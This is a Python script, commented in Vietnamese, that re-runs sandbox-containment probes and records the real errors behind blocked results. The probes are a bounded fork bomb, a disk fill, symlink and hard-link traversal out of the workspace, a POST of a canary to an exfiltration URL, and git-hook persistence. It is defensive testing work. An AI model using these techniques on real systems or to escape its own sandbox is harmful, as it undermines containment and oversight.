#!/usr/bin/env python3
"""probe_detail.py - lap lai DUNG thao tac cua mot probe va in errno/exception that.

Day la code CUA MINH (khong phai code model), dung de lay bang chung cho bai 3.4: voi moi
o "blocked", lap lai dung thao tac goc cua probe (cung gioi han) roi in mot dong JSON:

    {"probe":..., "outcome":"LEAKED"|"error", "errno":"<ten>"|null,
     "exception":"<repr>", "progress":<so process/MB/...>}

Script KHONG tu phan loai that/gia. Viec do lam trong REPORT dua tren doi chung duong.
Cung gioi han voi ban goc: fork <=500 `sleep 5` roi kill het; disk <=256 MB roi xoa;
link tao trong WORKSPACE roi xoa; urlopen timeout 3s; git hook dung lai git_hook_probe
va doc dong stderr cua no.

Cach dung:  python3 tools/probe_detail.py <probe-name> [canary]
  <probe-name> la mot khoa cua run_probes.py:
  fork_bomb | disk_fill | symlink_traversal | hard_link | exfiltration | git_hook_persistence
"""
import contextlib
import errno as errno_mod
import io
import json
import os
import subprocess
import sys
import urllib.request

# Chen thu muc probes/ cua repo (tinh tu __file__) vao sys.path de `from probes import ...` chay.
_REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..", ".."))
sys.path.insert(0, os.path.join(_REPO, "probes"))

from probes import OUTSIDE, WORKSPACE, EXFIL_URL, git_hook_probe, _writable_path  # noqa: E402


def _errno_name(exc):
    """Ten errno (vd. 'EROFS') neu lay duoc, nguoc lai None. Xu ly ca URLError boc OSError."""
    e = getattr(exc, "errno", None)
    if e is None:
        reason = getattr(exc, "reason", None)
        e = getattr(reason, "errno", None)
    if e is None:
        return None
    return errno_mod.errorcode.get(e, str(e))


def _result(probe, outcome, exc=None, progress=0):
    return {
        "probe": probe,
        "outcome": outcome,
        "errno": _errno_name(exc) if exc is not None else None,
        "exception": repr(exc) if exc is not None else None,
        "progress": progress,
    }


def detail_fork(n=500):
    """Giong fork_probe: tao <=n process `sleep 5` roi kill het. progress = so process tao duoc."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return _result("fork_bomb", "LEAKED", progress=len(procs))
    except OSError as e:
        return _result("fork_bomb", "error", e, progress=len(procs))
    finally:
        for p in procs:
            p.kill()
            p.wait()


def detail_disk(mb=256):
    """Giong disk_probe: ghi <=mb MB vao cho ghi duoc dau tien roi xoa. progress = so MB ghi duoc."""
    path = os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return _result("disk_fill", "error",
                       OSError("khong tim duoc cho nao ghi duoc de thu gioi han dung luong"))
    if os.path.lexists(path):
        # khong ghi de du lieu co san: dung file anh em ten duy nhat
        path = "%s.d24tmp.%d.%s" % (path, os.getpid(), os.urandom(4).hex())
    created = False
    written = 0
    try:
        fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        created = True
        with os.fdopen(fd, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
                written += 1
        return _result("disk_fill", "LEAKED", progress=written)
    except OSError as e:
        return _result("disk_fill", "error", e, progress=written)
    finally:
        if created and os.path.isfile(path):
            os.remove(path)


def _detail_link(probe, make_link, link):
    """Giong _write_through: tao link trong WORKSPACE, ghi xuyen link toi OUTSIDE, roi xoa."""
    created = False
    try:
        make_link(OUTSIDE, link)
        created = True
        with open(link, "a") as f:
            f.write("x")
        return _result(probe, "LEAKED", progress=1)
    except OSError as e:
        return _result(probe, "error", e, progress=0)
    finally:
        if created and os.path.lexists(link):
            os.remove(link)


def detail_symlink():
    return _detail_link("symlink_traversal", os.symlink,
                        os.path.join(WORKSPACE, "evil_symlink"))


def detail_hardlink():
    return _detail_link("hard_link", os.link,
                        os.path.join(WORKSPACE, "evil_hardlink"))


def detail_exfil(canary):
    """Giong exfil_probe: urlopen EXFIL_URL voi timeout 3s. progress = 1 neu gui duoc."""
    try:
        urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return _result("exfiltration", "LEAKED", progress=1)
    except OSError as e:
        return _result("exfiltration", "error", e, progress=0)


def detail_git_hook():
    """Dung lai git_hook_probe, bat dong stderr `git_hook_probe: <result> <name> <msg>`.

    git_hook_probe tra ve 'LEAKED' | 'blocked' | 'error: ...' va in errno that ra stderr.
    Day phan giai dong stderr de lay errno that ma khong doi logic probe (chi doc).
    """
    buf = io.StringIO()
    with contextlib.redirect_stderr(buf):
        ret = git_hook_probe()
    line = buf.getvalue().strip().splitlines()[-1] if buf.getvalue().strip() else ""
    name, msg = None, "-"
    if line.startswith("git_hook_probe:"):
        parts = line.split(None, 3)  # ['git_hook_probe:', result, name, msg]
        if len(parts) >= 3:
            name = parts[2]
        if len(parts) >= 4:
            msg = parts[3]
    outcome = "LEAKED" if ret == "LEAKED" else "error"
    errname = None if (name in (None, "-")) else name
    res = {
        "probe": "git_hook_persistence",
        "outcome": outcome,
        "errno": errname,
        "exception": f"git_hook_probe returned {ret!r}; stderr={line!r}",
        "progress": 1 if ret == "LEAKED" else 0,
    }
    return res


_DISPATCH = {
    "fork_bomb": lambda canary: detail_fork(),
    "disk_fill": lambda canary: detail_disk(),
    "symlink_traversal": lambda canary: detail_symlink(),
    "hard_link": lambda canary: detail_hardlink(),
    "exfiltration": lambda canary: detail_exfil(canary),
    "git_hook_persistence": lambda canary: detail_git_hook(),
}


def main(argv):
    if len(argv) < 2 or argv[1] not in _DISPATCH:
        sys.stderr.write(
            "usage: probe_detail.py <probe-name> [canary]\n"
            "  probe-name: " + " | ".join(_DISPATCH) + "\n")
        return 2
    probe = argv[1]
    canary = argv[2] if len(argv) > 2 else "LOGIX_CANARY_0000000000000000"
    res = _DISPATCH[probe](canary)
    print(json.dumps(res, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
